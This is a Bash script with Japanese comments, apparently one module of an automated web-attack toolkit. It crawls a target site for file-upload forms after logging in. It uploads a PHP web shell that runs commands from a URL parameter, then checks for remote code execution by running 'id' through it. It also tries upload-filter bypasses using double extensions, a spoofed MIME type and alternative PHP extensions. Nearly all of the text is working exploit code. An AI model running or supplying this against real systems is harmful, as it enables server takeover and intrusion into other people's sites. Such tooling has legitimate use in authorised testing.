#!/bin/bash
# 安全でないファイルアップロード
# クロールでファイルアップロードフォームを発見してウェブシェルを送信

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== 安全でないファイルアップロード ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: クロールしてファイルアップロードフォームを発見
log "Step1: サイトをクロールしてファイルアップロードフォームを発見..."
if [ ! -f "$DISCOVERED_URLS" ]; then
    crawl_site
fi

# "エンドポイント|フィールド名" の組で保持する（フォームごとにfile input の name は異なる: file, csv など）
UPLOAD_ENDPOINTS=()
log "Step2: アップロード系フォームを探索..."
while IFS= read -r path; do
    BODY=$(get "$path")
    # multipart/form-data または type=file を持つフォームを探す
    HAS_FILE=$(echo "$BODY" | grep -ciE "type=[\"']?file[\"']?|enctype=[\"']?multipart")
    if [ "$HAS_FILE" -gt 0 ]; then
        ACTION=$(echo "$BODY" | grep -oP 'action="\K[^"]+' | strip_origin | head -1)
        FIELD=$(echo "$BODY" | grep -oP '<input[^>]+type="file"[^>]+name="\K[^"]+' | head -1)
        [ -z "$FIELD" ] && FIELD="file"
        ok "ファイルアップロードフォーム発見: $path (action=$ACTION field=$FIELD)"
        [ -n "$ACTION" ] && UPLOAD_ENDPOINTS+=("$ACTION|$FIELD") || UPLOAD_ENDPOINTS+=("$path|$FIELD")
    fi
    sleep 0.1
done < <(head -40 "$DISCOVERED_URLS" 2>/dev/null)
sleep_delay

# フォームのactionからも探す（フィールド名は不明なのでデフォルト file）
UPLOAD_FORMS=$(find_forms_matching "(upload|file|attach|import)")
for action in $UPLOAD_FORMS; do
    ok "アップロード系フォーム発見: $action"
    UPLOAD_ENDPOINTS+=("$action|file")
done

# クロールで見つからなければよくあるパスを試す
if [ ${#UPLOAD_ENDPOINTS[@]} -eq 0 ]; then
    log "クロールで未発見。よくあるアップロードパスを試行..."
    FALLBACK=("/files/upload" "/upload" "/api/upload" "/attachments" "/media/upload" "/import")
    for path in "${FALLBACK[@]}"; do
        CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL$path")
        if [ "$CODE" != "404" ] && [ "$CODE" != "000" ]; then
            ok "アップロードパス候補: $path (HTTP $CODE)"
            UPLOAD_ENDPOINTS+=("$path|file")
        fi
        sleep 0.2
    done
fi
sleep_delay

# Step3: 発見したエンドポイントにウェブシェルをアップロード
WEBSHELL='<?php system($_GET["cmd"]); ?>'

for entry in $(printf '%s\n' "${UPLOAD_ENDPOINTS[@]}" | sort -u | head -3); do
    endpoint=$(echo "$entry" | cut -d'|' -f1)
    field=$(echo "$entry" | cut -d'|' -f2)
    log "アップロード対象: $endpoint (field=$field)"

    # まず正常なテキストファイルでCSRFトークンを確認しながら動作確認
    CSRF=$(get_csrf "$(echo "$endpoint" | sed 's|/upload||; s|/files.*||')/")
    [ -z "$CSRF" ] && CSRF=$(get_csrf "/dashboard")

    log "Step3a: 正常ファイルで動作確認..."
    echo "hello" > /tmp/test_upload.txt
    NORMAL_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL$endpoint" \
        -F "_token=$CSRF" \
        -F "${field}=@/tmp/test_upload.txt;type=text/plain")
    ok "テキストアップロード: HTTP $NORMAL_CODE"
    sleep_delay

    log "Step3b: PHPウェブシェルをアップロード..."
    echo "$WEBSHELL" > /tmp/shell.php
    CSRF=$(get_csrf "/dashboard")

    RESP=$(curl -s \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL$endpoint" \
        -F "_token=$CSRF" \
        -F "${field}=@/tmp/shell.php;type=application/x-php")
    ok "PHPウェブシェルアップロード完了"

    # アップロードされたファイルのパスを応答から探す
    SHELL_PATH=$(echo "$RESP" | grep -oP '(/storage|/uploads|/files)/[^"<\s]+\.php' | head -1)
    if [ -n "$SHELL_PATH" ]; then
        ok "ウェブシェルパス発見: $SHELL_PATH"
        CMD_RESP=$(curl -s "$BASE_URL$SHELL_PATH?cmd=id")
        if echo "$CMD_RESP" | grep -qi "uid="; then
            ok "!!! RCE成功: $CMD_RESP !!!"
        fi
    fi

    log "Step3c: 二重拡張子・MIMEタイプ偽装を試行..."
    cp /tmp/shell.php /tmp/shell.php.jpg
    CSRF=$(get_csrf "/dashboard")
    curl -s -o /dev/null \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL$endpoint" \
        -F "_token=$CSRF" \
        -F "${field}=@/tmp/shell.php.jpg;type=image/jpeg"
    ok "二重拡張子アップロード完了"

    # .phtml / .php5 などの代替拡張子
    for ext in phtml php5 php7 phar; do
        cp /tmp/shell.php /tmp/shell.$ext
        CSRF=$(get_csrf "/dashboard")
        curl -s -o /dev/null \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            -X POST "$BASE_URL$endpoint" \
            -F "_token=$CSRF" \
            -F "${field}=@/tmp/shell.$ext;type=image/jpeg"
        ok "代替拡張子 .$ext アップロード完了"
        sleep 0.3
    done
    sleep_delay
done

rm -f /tmp/test_upload.txt /tmp/shell.php /tmp/shell.php.jpg /tmp/shell.phtml /tmp/shell.php5 /tmp/shell.php7 /tmp/shell.phar
log "ファイルアップロード攻撃完了"
